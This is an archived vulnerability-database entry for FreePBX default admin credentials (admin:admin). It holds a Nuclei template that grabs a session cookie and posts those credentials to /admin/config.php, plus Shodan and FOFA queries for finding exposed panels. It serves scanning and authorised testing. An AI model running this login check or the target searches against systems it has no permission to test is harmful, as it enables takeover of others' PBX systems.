---
title: 'freepbx-default-login: FreePBX - Default Admin Credentials'
cve: ''
severity: 高危
type: ''
vendor: sangoma
product: FreePBX
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/freepbx-default-login.yaml
biupoc_url: https://poc.biu.life/ti/qeU7V24GgD6qf0mJF8qLx36tvcB8uPMcUBM_59UeXozrld1CEla_FQIEJ5dLN1FvbUBi6KkABlp28QN-qiPSyapa-Rv9ZEcYBJmIgA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/freepbx-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/freepbx-default-admin-credentials_29115
- https://community.freepbx.org/t/freepbx-default-admin-passwords/9221
- https://community.freepbx.org/t/what-is-the-default-web-login-password/7180
- https://community.freepbx.org/t/default-passwords-for-asterisk-and-freepbx/6828
- https://www.freepbxhosting.com/reset-freepbx-password/
- https://www.reddit.com/r/VOIP/comments/pqnuqm/what_is_default_login_and_password_for_freepbx/
- https://community.freepbx.org/t/freepbx-14-default-root-password/46787
- https://www.foxcloud.net/kb/applications-and-solutions/virtual-pbx/how-to-change-freepbx-and-asterisk-default-password.php
- https://s4e.io/tools/freepbx-default-admin-credentials-7024
---

# freepbx-default-login: FreePBX - Default Admin Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qeU7V24GgD6qf0mJF8qLx36tvcB8uPMcUBM_59UeXozrld1CEla_FQIEJ5dLN1FvbUBi6KkABlp28QN-qiPSyapa-Rv9ZEcYBJmIgA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：FreePBX
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected FreePBX administration panel was using default admin credentials (admin:admin). An attacker could gain full administrative access to the PBX system, manage extensions, trunks, and call routing.

## PoC

```yaml
id: freepbx-default-login

info:
  name: FreePBX - Default Admin Credentials
  author: 0x_Akoko
  severity: high
  description: |
    Detected FreePBX administration panel was using default admin credentials (admin:admin). An attacker could gain full administrative access to the PBX system, manage extensions, trunks, and call routing.
  reference:
    - https://www.freepbx.org/
    - https://community.freepbx.org/t/freepbx-default-admin-passwords/9221
  metadata:
    verified: true
    max-request: 2
    vendor: sangoma
    product: freepbx
    shodan-query: http.title:"FreePBX"
    fofa-query: title="FreePBX"
  tags: freepbx,default-login,auth,misconfig

variables:
  username: "admin"
  password: "admin"

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /admin/config.php HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'status_code == 200'
          - 'contains(body, "FreePBX")'
        condition: and

    extractors:
      - type: regex
        name: session
        part: header
        group: 1
        internal: true
        regex:
          - 'Set-Cookie: (PHPSESSID=[^;]+)'

  - raw:
      - |
        POST /admin/config.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: {{session}}

        username={{username}}&password={{password}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "FreePBX Administration")'
          - '!contains(body, "loginform")'
        condition: and
# digest: 4b0a004830460221009e7906210597eadd48c55146c313990153fb4492a6d426aca6c4d74fafe90178022100b59bc9c4e33b1001afdcf54b698b758ca00ef311e266a7044936ed3fdb158508:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_freepbx-default-login-freepbx-default-admin-credentials.yaml`](../../pocs/2026/2026_freepbx-default-login-freepbx-default-admin-credentials.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/freepbx-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/freepbx-default-admin-credentials_29115
- https://community.freepbx.org/t/freepbx-default-admin-passwords/9221
- https://community.freepbx.org/t/what-is-the-default-web-login-password/7180
- https://community.freepbx.org/t/default-passwords-for-asterisk-and-freepbx/6828
- https://www.freepbxhosting.com/reset-freepbx-password/
- https://www.reddit.com/r/VOIP/comments/pqnuqm/what_is_default_login_and_password_for_freepbx/
- https://community.freepbx.org/t/freepbx-14-default-root-password/46787
- https://www.foxcloud.net/kb/applications-and-solutions/virtual-pbx/how-to-change-freepbx-and-asterisk-default-password.php
- https://s4e.io/tools/freepbx-default-admin-credentials-7024
